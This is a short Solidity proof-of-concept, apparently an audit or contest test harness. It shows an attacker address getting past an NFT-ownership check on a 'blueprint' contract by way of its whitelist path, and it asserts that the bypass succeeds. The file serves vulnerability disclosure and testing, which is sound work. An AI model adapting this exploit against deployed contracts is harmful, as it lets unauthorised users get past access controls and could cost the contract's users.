// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_207_L05_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA11CE);
        _attacker(attacker);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(attacker);

        bytes32 pid = keccak256(abi.encodePacked("whitelistBypass", block.timestamp));
        string memory proposal = "proposal";
        string memory url = "url";

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithWhitelistUsers(bytes32,string,address,string,uint256)",
            pid, proposal, address(0), url, 1
        );

        vm.prank(attacker);
        bool ok = _bypass("whitelistSkipsNFTOwnership", address(blueprint), data);
        assertTrue(ok, "whitelist path did not bypass NFT ownership check");
    }
}
